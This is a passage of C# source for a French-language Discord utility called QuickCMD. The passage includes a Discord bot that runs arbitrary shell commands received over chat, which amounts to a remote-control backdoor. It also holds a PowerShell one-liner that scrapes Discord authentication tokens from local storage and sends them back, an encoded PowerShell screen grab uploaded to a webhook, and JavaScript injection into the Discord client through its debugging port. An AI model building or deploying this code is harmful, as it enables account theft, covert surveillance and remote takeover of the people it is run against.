                    try{using(StreamReader sr=new StreamReader(wex.Response.GetResponseStream())){err=sr.ReadToEnd();}}catch{err=wex.Message;}
                    Console.WriteLine("  Erreur API: "+err);
                    Console.Write("  [R] Reessayer  [N] Nouveau token  [0] Retour  > ");
                    string c=Console.ReadLine().ToLower();
                    if(c=="0") return;
                    if(c=="n") { Console.Write("  Token: "); token=Console.ReadLine().Trim(); continue; }
                    if(c=="r") continue;
                    return;
                } catch(Exception ex) { Console.WriteLine("  Erreur: "+ex.Message); Any(); return; }
            }
            // Charger guilds
            string guildsJson="";
            try { WebClient wc=new WebClient(); wc.Headers.Add("Authorization",token); guildsJson=wc.DownloadString("https://discord.com/api/v9/users/@me/guilds"); } catch {}
            while(true) {
                ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("DISCORD CHAT - "+myName);
                Console.Write("  Token: "); Acc(); Console.Write(token.Substring(0,Math.Min(24,token.Length))+"..."); Re();
                Console.Write("  |  ID: "); Acc(); Console.WriteLine(myId); Re();
                Console.WriteLine("  " + new string('\u2500',Math.Min(50,Console.WindowWidth-4)));
                Console.ForegroundColor=ConsoleColor.Cyan; Console.WriteLine("  \u25b6 [1] Liste serveurs (+ channels)"); Re();
                Console.WriteLine("  \u25b6 [2] Message rapide (channel ID)");
                Console.WriteLine("  \u25b6 [3] Lire messages d'un channel");
                Console.WriteLine("  \u25b6 [4] Chat interactif");
                Console.ForegroundColor=ConsoleColor.DarkGray; Console.WriteLine("  \u25b6 [0] Retour\n"); Re();
                string opt=Console.ReadLine();
                if(opt=="0") return;
                if(opt=="1") {
                    // Parse guilds
                    string[] guildBlocks=guildsJson.Split(new string[]{"{\"id\":"},StringSplitOptions.RemoveEmptyEntries);
                    if(guildBlocks.Length<2) { Console.WriteLine("  Aucun serveur trouve."); Any(); continue; }
                    var guilds=new System.Collections.Generic.List<string[]>();
                    for(int gi=1;gi<guildBlocks.Length;gi++) {
                        string g=guildBlocks[gi];
                        int idS=g.IndexOf('\"')+1; int idE=g.IndexOf('\"',idS);
                        string gid=g.Substring(idS,idE-idS);
                        int nS=g.IndexOf("\"name\":\"")+8; int nE=g.IndexOf('\"',nS);
                        string gname=g.Substring(nS,nE-nS);
                        guilds.Add(new string[]{gid,gname});
                    }
                    Console.WriteLine("\n  Serveurs:\n");
                    for(int gi=0;gi<guilds.Count;gi++) Console.WriteLine("  ["+(gi+1)+"] "+guilds[gi][1]+" ("+guilds[gi][0]+")");
                    Console.Write("\n  > ");
                    string gsel=Console.ReadLine(); int gidx;
                    if(!int.TryParse(gsel,out gidx)||gidx<1||gidx>guilds.Count) continue;
                    gidx--;
                    // Get channels
                    string chJson="";
                    try { WebClient wc2=new WebClient(); wc2.Headers.Add("Authorization",token); chJson=wc2.DownloadString("https://discord.com/api/v9/guilds/"+guilds[gidx][0]+"/channels"); } catch {}
                    string[] chBlocks=chJson.Split(new string[]{"{\"id\":"},StringSplitOptions.RemoveEmptyEntries);
                    Console.WriteLine("\n  Channels textuels:\n");
                    for(int ci=1;ci<chBlocks.Length;ci++) {
                        string c=chBlocks[ci];
                        int typeS=c.IndexOf("\"type\":")+7; int typeE=c.IndexOf(',',typeS);
                        int ctype; int.TryParse(c.Substring(typeS,typeE-typeS).Trim(),out ctype);
                        if(ctype!=0) continue;
                        int idS=c.IndexOf('\"')+1; int idE=c.IndexOf('\"',idS);
                        string cid=c.Substring(idS,idE-idS);
                        int nS=c.IndexOf("\"name\":\"")+8; int nE=c.IndexOf('\"',nS);
                        string cname=c.Substring(nS,nE-nS);
                        Console.WriteLine("  #"+cname+" ("+cid+")");
                    }
                    Any();
                }
                else if(opt=="2") {
                    Console.Write("  Channel ID: "); string ch=Console.ReadLine().Trim(); if(ch.Length==0) continue;
                    Console.Write("  Message: "); string msg=Console.ReadLine(); if(msg.Length==0) continue;
                    try {
                        WebClient wc=new WebClient(); wc.Headers.Add("Authorization",token); wc.Headers.Add("Content-Type","application/json");
                        string json="{\"content\":\""+msg.Replace("\\","\\\\").Replace("\"","\\\"")+"\"}";
                        string resp=wc.UploadString("https://discord.com/api/v9/channels/"+ch+"/messages","POST",json);
                        Console.Write("  "); Console.ForegroundColor=ConsoleColor.Green; Console.Write('\u2713'); Re(); Console.Write("  Message envoye (ID: "+ExtractId(resp)+")");
                    } catch(WebException wex) { Console.WriteLine("  Erreur"); try{using(StreamReader sr=new StreamReader(wex.Response.GetResponseStream())){Console.WriteLine("  "+sr.ReadToEnd());}}catch{Console.WriteLine("  "+wex.Message);} }
                    Any();
                }
                else if(opt=="3") {
                    Console.Write("  Channel ID: "); string ch=Console.ReadLine().Trim(); if(ch.Length==0) continue;
                    Console.Write("  Nombre de messages (max 50): "); string lopt=Console.ReadLine(); int limit=15;
                    int.TryParse(lopt,out limit); if(limit<1) limit=15; if(limit>50) limit=50;
                    Console.WriteLine("\n  " + new string('\u2500',Math.Min(60,Console.WindowWidth-4)));
                    try {
                        WebClient wc=new WebClient(); wc.Headers.Add("Authorization",token);
                        string msgs=wc.DownloadString("https://discord.com/api/v9/channels/"+ch+"/messages?limit="+limit);
                        string[] blocks=msgs.Split(new string[]{"{\"id\":"},StringSplitOptions.RemoveEmptyEntries);
                        for(int mi=blocks.Length-1;mi>=1;mi--) {
                            string b=blocks[mi];
                            // Extract author + content
                            int auS=b.IndexOf("\"username\":\"")+12; int auE=b.IndexOf('\"',auS);
                            string author=auS>=12?b.Substring(auS,auE-auS):"?";
                            int coS=b.IndexOf("\"content\":\"")+11; int coE=coS;
                            if(coS>=11) {
                                coE=coS; while(coE<b.Length) { if(b[coE]=='\\'&&coE+1<b.Length) coE+=2; else if(b[coE]=='\"') break; else coE++; }
                            }
                            string content=coS>=11?DecodeJsonString(b.Substring(coS,coE-coS)):"";
                            if(content.Length>150) content=content.Substring(0,150)+"...";
                            Console.ForegroundColor=author==myName?ConsoleColor.Cyan:ConsoleColor.Green;
                            Console.Write("  "+author+": "); Re(); Console.WriteLine(content);
                        }
                    } catch(Exception ex) { Console.WriteLine("  Erreur: "+ex.Message); }
                    Console.WriteLine("  " + new string('\u2500',Math.Min(60,Console.WindowWidth-4)));
                    Any();
                }
                else if(opt=="4") {
                    Console.Write("  Channel ID: "); string ch=Console.ReadLine().Trim(); if(ch.Length==0) continue;
                    ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("CHAT - #"+ch);
                    Console.WriteLine("  Tapez 'exit' pour quitter, 'refresh' pour rafraichir\n");
                    while(true) {
                        Console.Write("  "); Console.ForegroundColor=ConsoleColor.Cyan; Console.Write("\u25b6 "); Re();
                        string input=Console.ReadLine();
                        if(input=="exit"||input=="0") break;
                        if(input=="refresh") {
                            // Read last messages
                            try {
                                WebClient wc=new WebClient(); wc.Headers.Add("Authorization",token);
                                string msgs=wc.DownloadString("https://discord.com/api/v9/channels/"+ch+"/messages?limit=5");
                                string[] blocks=msgs.Split(new string[]{"{\"id\":"},StringSplitOptions.RemoveEmptyEntries);
                                for(int mi=blocks.Length-1;mi>=1;mi--) {
                                    string b=blocks[mi];
                                    int auS=b.IndexOf("\"username\":\"")+12; int auE=b.IndexOf('\"',auS);
                                    string author=auS>=12?b.Substring(auS,auE-auS):"?";
                                    int coS=b.IndexOf("\"content\":\"")+11; int coE=coS;
                                    if(coS>=11) { coE=coS; while(coE<b.Length){if(b[coE]=='\\'&&coE+1<b.Length)coE+=2;else if(b[coE]=='\"')break;else coE++;} }
                                    string content=coS>=11?DecodeJsonString(b.Substring(coS,coE-coS)):"";
                                    if(content.Length>150) content=content.Substring(0,150)+"...";
                                    Console.ForegroundColor=author==myName?ConsoleColor.Cyan:ConsoleColor.Green;
                                    Console.Write("  "+author+": "); Re(); Console.WriteLine(content);
                                }
                            } catch(Exception ex) { Console.WriteLine("  Erreur: "+ex.Message); }
                            continue;
                        }
                        if(input.Length==0) continue;
                        try {
                            WebClient wc=new WebClient(); wc.Headers.Add("Authorization",token); wc.Headers.Add("Content-Type","application/json");
                            string json="{\"content\":\""+input.Replace("\\","\\\\").Replace("\"","\\\"")+"\"}";
                            string resp=wc.UploadString("https://discord.com/api/v9/channels/"+ch+"/messages","POST",json);
                            Console.ForegroundColor=ConsoleColor.DarkGray; Console.WriteLine("  \u2713 envoye"); Re();
                        } catch(WebException wex) {
                            Console.ForegroundColor=ConsoleColor.Red; Console.WriteLine("  \u2716 Erreur"); Re();
                            try{using(StreamReader sr=new StreamReader(wex.Response.GetResponseStream())){Console.WriteLine("    "+sr.ReadToEnd());}}catch{}
                        }
                    }
                }
            }
        }

        static string ExtractId(string json) {
            try {
                int i=json.IndexOf("\"id\"");
                if(i<0) return "?";
                i=json.IndexOf('\"',i+4)+1;
                int e=json.IndexOf('\"',i);
                return json.Substring(i,e-i);
            } catch { return "?"; }
        }

        static int ExtractOpCode(string json) {
            int i=json.IndexOf("\"op\":");
            if(i<0) return -1;
            i+=5;
            int e=json.IndexOf(',',i);
            if(e<0) e=json.IndexOf('}',i);
            int op;
            int.TryParse(json.Substring(i,e-i).Trim(),out op);
            return op;
        }

        static string ExtractEventType(string json) {
            int i=json.IndexOf("\"t\":\"");
            if(i<0) return "";
            i+=5;
            int e=json.IndexOf('\"',i);
            return json.Substring(i,e-i);
        }

        static void RunDiscordBot() {
            ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("BOT DISCORD - CONTROLE PC");
            if(discordBotToken.Length==0) {
                Console.Write("\n  Token du bot Discord: ");
                discordBotToken=Console.ReadLine().Trim();
                if(discordBotToken.Length==0) return;
                Console.Write("  Prefixe de commande (ex: !): ");
                discordBotPrefix=Console.ReadLine().Trim();
                if(discordBotPrefix.Length==0) discordBotPrefix="!";
                Console.Write("  ID du proprietaire (vide = aucun): ");
                discordBotOwnerId=Console.ReadLine().Trim();
                try { File.WriteAllText(appDir+"\\bot_config.txt",discordBotToken+"|"+discordBotPrefix+"|"+discordBotOwnerId); } catch {}
            }
            discordBotRunning=true;
            discordBotThread=new Thread(()=>{
                while(discordBotRunning) {
                    try {
                        string myId="", myName="";
                        using(ClientWebSocket ws=new ClientWebSocket()) {
                            CancellationToken ct=CancellationToken.None;
                            Console.WriteLine("  Connexion au Gateway...");
                            ws.ConnectAsync(new Uri("wss://gateway.discord.gg/?v=10&encoding=json"),ct).GetAwaiter().GetResult();
                            Console.WriteLine("  Connecte au Gateway. State="+ws.State);

                            object sendLock=new object();
                            int heartbeatInterval=41250;
                            int lastSeq=0;
                            bool hbRun=true;
                            Thread hbThread=null;
                            List<byte> msgBuf=new List<byte>();

                            while(discordBotRunning&&ws.State==WebSocketState.Open) {
                                byte[] buf=new byte[8192];

                                // Receive with timeout via Task.WhenAny to avoid permanent block
                                var recvTask=ws.ReceiveAsync(new ArraySegment<byte>(buf,0,buf.Length),CancellationToken.None);
                                var timeoutTask=Task.Delay(heartbeatInterval+15000);
                                var completed=Task.WhenAny(recvTask,timeoutTask).GetAwaiter().GetResult();

                                if(completed==timeoutTask) {
                                    Console.WriteLine("  Timeout reception Gateway, reconnexion...");
                                    break;
                                }

                                var result=recvTask.GetAwaiter().GetResult();

                                if(result.MessageType==WebSocketMessageType.Close) {
                                    Console.WriteLine("  Fermeture Gateway: "+result.CloseStatus);
                                    break;
                                }
                                for(int i=0;i<result.Count;i++) msgBuf.Add(buf[i]);
                                if(!result.EndOfMessage) continue;

                                string json=Encoding.UTF8.GetString(msgBuf.ToArray(),0,msgBuf.Count);
                                msgBuf.Clear();

                                int op=ExtractOpCode(json);

                                if(op==10) {
                                    // Hello - get heartbeat interval
                                    int hi=json.IndexOf("\"heartbeat_interval\":");
                                    if(hi>=0) {
                                        hi=json.IndexOf(':',hi)+1;
                                        while(hi<json.Length&&json[hi]==' ') hi++;
                                        int he=json.IndexOf(',',hi);
                                        if(he<0) he=json.IndexOf('}',hi);
                                        int.TryParse(json.Substring(hi,he-hi).Trim(),out heartbeatInterval);
                                    }
                                    Console.WriteLine("  Heartbeat interval: "+heartbeatInterval+"ms");

                                    // Start heartbeat thread
                                    hbThread=new Thread(()=>{
                                        while(hbRun&&discordBotRunning) {
                                            Thread.Sleep(heartbeatInterval);
                                            if(!hbRun||!discordBotRunning) break;
                                            string hb="{\"op\":1,\"d\":"+lastSeq+"}";
                                            byte[] hbBuf=Encoding.UTF8.GetBytes(hb);
                                            lock(sendLock) {
                                                try { if(ws.State==WebSocketState.Open) ws.SendAsync(new ArraySegment<byte>(hbBuf,0,hbBuf.Length),WebSocketMessageType.Text,true,ct).GetAwaiter().GetResult(); } catch {}
                                            }
                                        }
                                    });
                                    hbThread.IsBackground=true;
                                    hbThread.Start();

                                    // Send Identify with DIRECT_MESSAGES intent
                                    // Ajoutez 32768 (MESSAGE_CONTENT) si vous avez active l'intent dans le Dev Portal
                                    int intents=4096;
                                    string id="{\"op\":2,\"d\":{\"token\":"+JsonEncode(discordBotToken)+
                                        ",\"intents\":"+intents+
                                        ",\"properties\":{\"os\":\"windows\",\"browser\":\"QuickCMD\",\"device\":\"QuickCMD\"}}}";
                                    byte[] idBuf=Encoding.UTF8.GetBytes(id);
                                    lock(sendLock) {
                                        ws.SendAsync(new ArraySegment<byte>(idBuf,0,idBuf.Length),WebSocketMessageType.Text,true,ct).GetAwaiter().GetResult();
                                    }
                                    Console.WriteLine("  Authentification envoyee. State="+ws.State);
                                }
                                else if(op==0) {
                                    // Dispatch - extract sequence number
                                    int si=json.IndexOf("\"s\":\"");
                                    if(si<0) si=json.IndexOf("\"s\":");
                                    if(si>=0) {
                                        si+=4;
                                        while(si<json.Length&&json[si]==' ') si++;
                                        int se=json.IndexOf(',',si);
                                        if(se<0) se=json.IndexOf('}',si);
                                        int s;
                                        if(int.TryParse(json.Substring(si,se-si).Trim(),out s)) lastSeq=s;
                                    }

                                    string t=ExtractEventType(json);

                                    if(t=="READY") {
                                        int ui=json.IndexOf("\"user\":{\"id\":\"");
                                        if(ui>=0) { ui+=14; int ue=json.IndexOf('\"',ui); myId=json.Substring(ui,ue-ui); }
                                        int ni=json.IndexOf("\"username\":\"");
                                        if(ni>=0) { ni+=11; int ne=json.IndexOf('\"',ni); myName=json.Substring(ni,ne-ni); }
                                        Console.WriteLine("  Bot connecte: "+myName+" ("+myId+")");
                                        Console.WriteLine("  Mode: Gateway WebSocket actif\n");
                                    }
                                    else if(t=="INTERACTION_CREATE") {
                                        // Handle slash commands
                                        Console.WriteLine("  Interaction recue");
                                        // Extract command name from data.name
                                        int di=json.IndexOf("\"data\":{\"id\":\"");
                                        int ni=-1;
                                        if(di>=0) ni=json.IndexOf("\"name\":\"",di);
                                        if(ni<0) { Console.WriteLine("  Impossible de parser le nom"); continue; }
                                        ni+=8; int ne=json.IndexOf('\"',ni);
                                        string cmdName=json.Substring(ni,ne-ni);
                                        Console.WriteLine("  Commande: /"+cmdName);

                                        // Extract interaction token
                                        int tki=json.IndexOf("\"token\":\"");
                                        string intToken="";
                                        if(tki>=0) { tki+=8; int tke=json.IndexOf('\"',tki); intToken=json.Substring(tki,tke-tki); }

                                        // Extract interaction ID (last "id":" before token = d.id)
                                        int ini=-1;
                                        if(tki>=0) ini=json.LastIndexOf("\"id\":\"",tki);
                                        if(ini<0) ini=json.IndexOf("\"id\":\"");
                                        string intId="";
                                        if(ini>=0) { ini+=6; int ine=json.IndexOf('\"',ini); intId=json.Substring(ini,ine-ini); }

                                        string slashResponse="Commande /"+cmdName+" non trouvee.";
                                        string[] scmds=LoadSlashCommands();
                                        foreach(string sc in scmds) {
                                            string[] sp=sc.Split('|');
                                            if(sp.Length>=3&&sp[0]==cmdName) { slashResponse=sp[2]; break; }
                                        }

                                        if(intId.Length>0&&intToken.Length>0) {
                                            try {
                                                using(WebClient wc2=new WebClient()) {
                                                    wc2.Headers.Add("Content-Type","application/json");
                                                    string rj="{\"type\":4,\"data\":{\"content\":\""+slashResponse.Replace("\\","\\\\").Replace("\"","\\\"").Replace("\n","\\n")+"\"}}";
                                                    wc2.UploadString("https://discord.com/api/v10/interactions/"+intId+"/"+intToken+"/callback","POST",rj);
                                                    Console.WriteLine("  Slash /"+cmdName+" repondu.");
                                                }
                                            } catch(Exception ex) { Console.WriteLine("  Erreur reponse slash: "+ex.Message); }
                                        }
                                    }
                                    else if(t=="MESSAGE_CREATE") {
                                        // Extract channel ID
                                        int ci=json.IndexOf("\"channel_id\":\"");
                                        if(ci<0) continue;
                                        ci+=13; int ce=json.IndexOf('\"',ci);
                                        string chId=json.Substring(ci,ce-ci);

                                        // Extract author ID
                                        int ai=json.IndexOf("\"author\":{\"id\":\"");
                                        if(ai<0) continue;
                                        ai+=15; int ae=json.IndexOf('\"',ai);
                                        string authId=json.Substring(ai,ae-ai);
                                        if(authId==myId) continue;
                                        if(discordBotOwnerId.Length>0&&authId!=discordBotOwnerId) continue;

                                        // Extract message ID (for REST fallback)
                                        string msgId="";
                                        int mi=json.IndexOf("\"id\":\"");
                                        if(mi>=0) { mi+=6; int me=json.IndexOf('\"',mi); msgId=json.Substring(mi,me-mi); }

                                        // Extract content (may be empty without MESSAGE_CONTENT intent)
                                        int cti=json.IndexOf("\"content\":\"");
                                        string content="";
                                        if(cti>=0) {
                                            cti+=11; int cte=json.IndexOf('\"',cti);
                                            content=json.Substring(cti,cte-cti);
                                            content=content.Replace("\\n","\n").Replace("\\\"","\"").Replace("\\\\","\\");
                                        }

                                        // Fallback: if content empty, fetch via REST (bypass MESSAGE_CONTENT intent requirement)
                                        if(content.Length==0&&msgId.Length>0) {
                                            try {
                                                using(WebClient wc2=new WebClient()) {
                                                    wc2.Headers.Add("Authorization","Bot "+discordBotToken);
                                                    string msgJson=wc2.DownloadString("https://discord.com/api/v10/channels/"+chId+"/messages/"+msgId);
                                                    int mci=msgJson.IndexOf("\"content\":\"");
                                                    if(mci>=0) { mci+=11; int mce=msgJson.IndexOf('\"',mci); content=msgJson.Substring(mci,mce-mci); }
                                                    content=content.Replace("\\n","\n").Replace("\\\"","\"").Replace("\\\\","\\");
                                                }
                                            } catch {}
                                        }

                                        if(!content.StartsWith(discordBotPrefix)) continue;

                                        string cmdText=content.Substring(discordBotPrefix.Length).Trim();
                                        Console.WriteLine("  Cmd de "+authId+": "+cmdText);
                                        string output=ExecBotCommand(cmdText);

                                        // Respond via REST
                                        try {
                                            using(WebClient wc2=new WebClient()) {
                                                wc2.Headers.Add("Authorization","Bot "+discordBotToken);
                                                wc2.Headers.Add("Content-Type","application/json");
                                                string rj="{\"content\":\""+output.Replace("\\","\\\\").Replace("\"","\\\"").Replace("\n","\\n").Replace("\r","").Replace("\t","\\t").Replace("\0","")+"\"}";
                                                if(rj.Length>2000) rj="{\"content\":\"[Trop long ("+output.Length+" chars)]\"}";
                                                wc2.UploadString("https://discord.com/api/v10/channels/"+chId+"/messages","POST",rj);
                                                Console.WriteLine("  Reponse envoyee.");
                                            }
                                        } catch(Exception ex) { Console.WriteLine("  Erreur envoi reponse: "+ex.Message); }
                                    }
                                }
                                else if(op==7) { Console.WriteLine("  Reconnexion demandee par Discord."); break; }
                                else if(op==9) { Console.WriteLine("  Session invalide, reconnexion..."); break; }
                            }

                            hbRun=false;
                            if(hbThread!=null&&hbThread.IsAlive) hbThread.Join(2000);
                            try { if(ws.State==WebSocketState.Open||ws.State==WebSocketState.CloseReceived) ws.CloseAsync(WebSocketCloseStatus.NormalClosure,"",CancellationToken.None).GetAwaiter().GetResult(); } catch {}
                        }
                    } catch(Exception ex) {
                        Console.WriteLine("  Erreur Gateway: "+ex.Message);
                    }
                    if(discordBotRunning) { Console.WriteLine("  Reconnexion dans 5s..."); Thread.Sleep(5000); }
                }
                Console.WriteLine("  Bot arrete.");
            });
            discordBotThread.IsBackground=true;
            discordBotThread.Start();
            Console.WriteLine("  Bot Gateway lance en arriere-plan !");
            Console.WriteLine("  Va dans Controleur Discord > [B] pour arreter.\n");
            Any();
        }

        static string ExecBotCommand(string cmdText) {
            try {
                if(cmdText=="help"||cmdText=="aide") {
                    return "**Commandes QuickCMD Bot** `"+discordBotPrefix+"help` `"+discordBotPrefix+"sysinfo` `"+discordBotPrefix+"ps` "+
                        "`"+discordBotPrefix+"lock` `"+discordBotPrefix+"shutdown` `"+discordBotPrefix+"tokens` "+
                        "`"+discordBotPrefix+"screen` `"+discordBotPrefix+"webhook <url>` `"+discordBotPrefix+"<cmd>`";
                }
                if(cmdText=="sysinfo") {
                    Process p=new Process();
                    p.StartInfo=new ProcessStartInfo{FileName="cmd.exe",Arguments="/c systeminfo|findstr /B /C:\"OS Name\" /C:\"OS Version\" /C:\"System Type\" /C:\"Total Physical Memory\" /C:\"Available Physical Memory\" /C:\"Host Name\"",
                    UseShellExecute=false,RedirectStandardOutput=true,RedirectStandardError=true,CreateNoWindow=true,StandardOutputEncoding=Encoding.Default};
                    p.Start(); string o=p.StandardOutput.ReadToEnd(); p.WaitForExit(10000);
                    return o.Replace("\r\n","\n");
                }
                if(cmdText=="ps") {
                    Process p=new Process();
                    p.StartInfo=new ProcessStartInfo{FileName="cmd.exe",Arguments="/c tasklist",
                    UseShellExecute=false,RedirectStandardOutput=true,CreateNoWindow=true,StandardOutputEncoding=Encoding.Default};
                    p.Start(); string o=p.StandardOutput.ReadToEnd(); p.WaitForExit(10000);
                    return o.Length>1500?o.Substring(0,1500)+"\n... tronque":o;
                }
                if(cmdText=="lock") { Process.Start("rundll32.exe","user32.dll,LockWorkStation"); return "Ecran verrouille."; }
                if(cmdText=="shutdown") { Process.Start("shutdown","/s /f /t 10"); return "Arret dans 10s."; }
                if(cmdText=="tokens") {
                    Process p=new Process();
                    p.StartInfo=new ProcessStartInfo{FileName="powershell",Arguments="-NoProfile -Command \"$r=[regex]'[a-zA-Z0-9_-]{24,28}\\.[a-zA-Z0-9_-]{6}\\.[a-zA-Z0-9_-]{27,39}';$p='$env:LOCALAPPDATA\\Discord','$env:LOCALAPPDATA\\DiscordPTB','$env:LOCALAPPDATA\\DiscordCanary';$p|%{$_+'\\Local Storage\\leveldb'}|?{Test-Path $_}|%{Get-ChildItem $_\\*.ldb,$_\\*.log|%{try{$c=[IO.File]::ReadAllText($_.FullName);$r.Matches($c)|%{$_.Value}}catch{}}}|Select -Unique\"",
                    UseShellExecute=false,RedirectStandardOutput=true,CreateNoWindow=true,StandardOutputEncoding=Encoding.Default};
                    p.Start(); string o=p.StandardOutput.ReadToEnd(); p.WaitForExit(15000);
                    return o.Length>0?o:"Aucun token trouve.";
                }
                if(cmdText.StartsWith("webhook ")) { webhookUrl=cmdText.Substring(8).Trim(); return "Webhook defini."; }
                if(cmdText=="screen") {
                    if(string.IsNullOrEmpty(webhookUrl)) return "Definis d'abord un webhook: `"+discordBotPrefix+"webhook <url>`";
                    Process.Start("powershell","-EncodedCommand "+Convert.ToBase64String(Encoding.Unicode.GetBytes(
                        "Add-Type -AssemblyName System.Drawing;$b=New-Object Drawing.Bitmap 1920,1080;$g=[Drawing.Graphics]::FromImage($b);$g.CopyFromScreen(0,0,0,0,$b.Size);"+
                        "$p=$env:TEMP+'\\sc.png';$b.Save($p);$g.Dispose();$b.Dispose();"+
                        "(New-Object Net.WebClient).UploadFile('"+webhookUrl.Replace("'","''")+"',$p);Remove-Item $p")));
                    return "Screenshot capture et envoye au webhook.";
                }
                if(cmdText.StartsWith("msg ")) {
                    string txt=cmdText.Substring(4);
                    if(!string.IsNullOrEmpty(webhookUrl)) {
                        Process.Start("powershell","-EncodedCommand "+Convert.ToBase64String(Encoding.Unicode.GetBytes(
                            "$w=New-Object Net.WebClient;$w.Headers.Add('Content-Type','application/json');"+
                            "$j=@{\"content\"='"+txt.Replace("'","''")+"'}|ConvertTo-Json -Compress;$w.UploadString('"+webhookUrl.Replace("'","''")+"',$j)")));
                    }
                    return "Message envoye au webhook.";
                }
                // Generic command
                Process p2=new Process();
                p2.StartInfo=new ProcessStartInfo{FileName="cmd.exe",Arguments="/c "+cmdText,
                    UseShellExecute=false,RedirectStandardOutput=true,RedirectStandardError=true,CreateNoWindow=true,StandardOutputEncoding=Encoding.Default};
                p2.Start();
                string o2=p2.StandardOutput.ReadToEnd()+p2.StandardError.ReadToEnd();
                p2.WaitForExit(15000);
                return o2.Length>0?o2:"[Commande executee, aucune sortie]";
            } catch(Exception ex) { return "Erreur: "+ex.Message; }
        }

        static void RunCustomMod(string[,] discs, string[] exePaths) {
            string modDir=appDir+"\\custom_mod";
            string cssPath=modDir+"\\custom.css";
            string jsPath=modDir+"\\custom.js";
            if(!Directory.Exists(modDir)) {
                Directory.CreateDirectory(modDir);
                File.WriteAllText(cssPath,"/* Custom CSS Discord */\n/* Exemple: .container-1r6BkT { background: #000 !important; } */\n");
                File.WriteAllText(jsPath,"// Custom JS Discord\n// Exemple: console.log('Custom mod loaded!');\n");
            }
            while(true) {
                ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("MOD DISCORD PERSONNALISE");
                Console.WriteLine("  Fichiers: custom.css | custom.js\n");
                Console.WriteLine("  [1] Editer CSS (Notepad)");
                Console.WriteLine("  [2] Editer JS (Notepad)");
                Console.WriteLine("  [3] Injecter dans Discord");
                Console.WriteLine("  [4] Auto-inject au demarrage");
                Console.WriteLine("  [0] Retour\n");
                string s=Console.ReadLine();
                if(s=="0") return;
                if(s=="1") { try{Process.Start("notepad.exe",cssPath);}catch(Exception ex){Console.WriteLine("  Erreur: "+ex.Message);} Any(); }
                if(s=="2") { try{Process.Start("notepad.exe",jsPath);}catch(Exception ex){Console.WriteLine("  Erreur: "+ex.Message);} Any(); }
                if(s=="3") {
                    string css=File.ReadAllText(cssPath);
                    string jsc=File.ReadAllText(jsPath);
                    string fullJs="(function(){var s=document.createElement('style');s.textContent="+JsonEncode(css)+";document.head.appendChild(s);})();\n"+jsc;
                    int dv=0;
                    Console.WriteLine("  Discord a injecter?");
                    for(int i=0;i<3;i++) { if(exePaths[i]!=null) Console.WriteLine("  ["+(i+1)+"] "+discs[i,0]); }
                    Console.Write("  > ");
                    dv=int.Parse(Console.ReadLine())-1;
                    if(dv<0||dv>2||exePaths[dv]==null) continue;
                    try {
                        InjectDiscordJS(exePaths[dv],fullJs);
                        Console.WriteLine("  Mod injecte !");
                    } catch(Exception ex) { Console.WriteLine("  ECHEC: "+ex.Message); }
                    Any();
                }
                if(s=="4") {
                    string cfgPath=appDir+"\\custom_mod\\autoload.cfg";
                    if(File.Exists(cfgPath)) { File.Delete(cfgPath); Console.WriteLine("  Auto-inject desactive."); }
                    else { File.WriteAllText(cfgPath,"1"); Console.WriteLine("  Auto-inject active ! (s'active au prochain demarrage)"); }
                    Any();
                }
            }
        }

        static string JsonEncode(string s) { return "\""+s.Replace("\\","\\\\").Replace("\"","\\\"").Replace("\n","\\n").Replace("\r","\\r").Replace("\t","\\t")+"\""; }

        static void InjectDiscordJS(string exePath, string js) {
            Console.Write("  Arret Discord... ");
            try{foreach(var p in Process.GetProcessesByName("Discord"))p.Kill();}catch{}
            try{foreach(var p in Process.GetProcessesByName("DiscordPTB"))p.Kill();}catch{}
            try{foreach(var p in Process.GetProcessesByName("DiscordCanary"))p.Kill();}catch{}
            Console.WriteLine("OK");
            Thread.Sleep(2000);
            Console.Write("  Demarrage mode debug... ");
            Process.Start(new ProcessStartInfo{FileName=exePath,Arguments="--remote-debugging-port=9222",UseShellExecute=true});
            Console.WriteLine("OK");
            string wsUrl=null;
            using(WebClient wc=new WebClient()) {
                for(int i=0;i<30;i++) {
                    try {
                        string json=wc.DownloadString("http://localhost:9222/json");
                        int p=0;
                        while(true) { p=json.IndexOf("\"webSocketDebuggerUrl\"",p); if(p<0) break;
                            int s=json.IndexOf('\"',p+22)+1; int e=json.IndexOf('\"',s);
                            string url=json.Substring(s,e-s).Replace("\\/","/");
                            if(url.Contains("/page/")) { wsUrl=url; break; } p=e+1; }
                        if(wsUrl!=null) break;
                    } catch {}
                    Console.Write("."); Thread.Sleep(1000);
                }
            }
            if(wsUrl==null) throw new Exception("Port debug indisponible");
            Console.WriteLine(" OK\n  Attente chargement...");
            Thread.Sleep(8000);
            Console.Write("  Injection... ");
            var cts=new CancellationTokenSource(15000);
            using(ClientWebSocket ws=new ClientWebSocket()) {
                ws.ConnectAsync(new Uri(wsUrl),cts.Token).GetAwaiter().GetResult();
                string cmd="{\"id\":1,\"method\":\"Runtime.evaluate\",\"params\":{\"expression\":"+JsonEncode(js)+",\"returnByValue\":true,\"awaitPromise\":true}}";
                byte[] buf=Encoding.UTF8.GetBytes(cmd);
                ws.SendAsync(new ArraySegment<byte>(buf,0,buf.Length),WebSocketMessageType.Text,true,cts.Token).GetAwaiter().GetResult();
                var rbuf=new byte[131072];
                var result=ws.ReceiveAsync(new ArraySegment<byte>(rbuf,0,rbuf.Length),cts.Token).GetAwaiter().GetResult();
                string resp=Encoding.UTF8.GetString(rbuf,0,result.Count);
                if(resp.Contains("\"exceptionDetails\"")) throw new Exception("JS injecte mais contient des erreurs");
                ws.CloseAsync(WebSocketCloseStatus.NormalClosure,"Done",CancellationToken.None).GetAwaiter().GetResult();
            }
        }

        static void RunLogSystem() {
            while(true) {
                ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("SYSTEME DE LOGS");
                if(!Directory.Exists(logDir)) Directory.CreateDirectory(logDir);
                string[] logs=Directory.GetFiles(logDir,"*.log");
                Console.WriteLine("  Logs disponibles: "+logs.Length+" fichiers\n");
                Console.WriteLine("  [1] Generer un log de test");
                Console.WriteLine("  [2] Voir les logs recents");
                Console.WriteLine("  [3] Effacer tous les logs");
                Console.WriteLine("  [4] Logger l'etat du systeme");
                Console.WriteLine("  [0] Retour\n");
                string s=Console.ReadLine();
                if(s=="0") return;
                else if(s=="1") {
                    WriteLog("Test de log: systeme OK");
                    Console.WriteLine("  Log de test genere.");
                    Any();
                }
                else if(s=="2") {
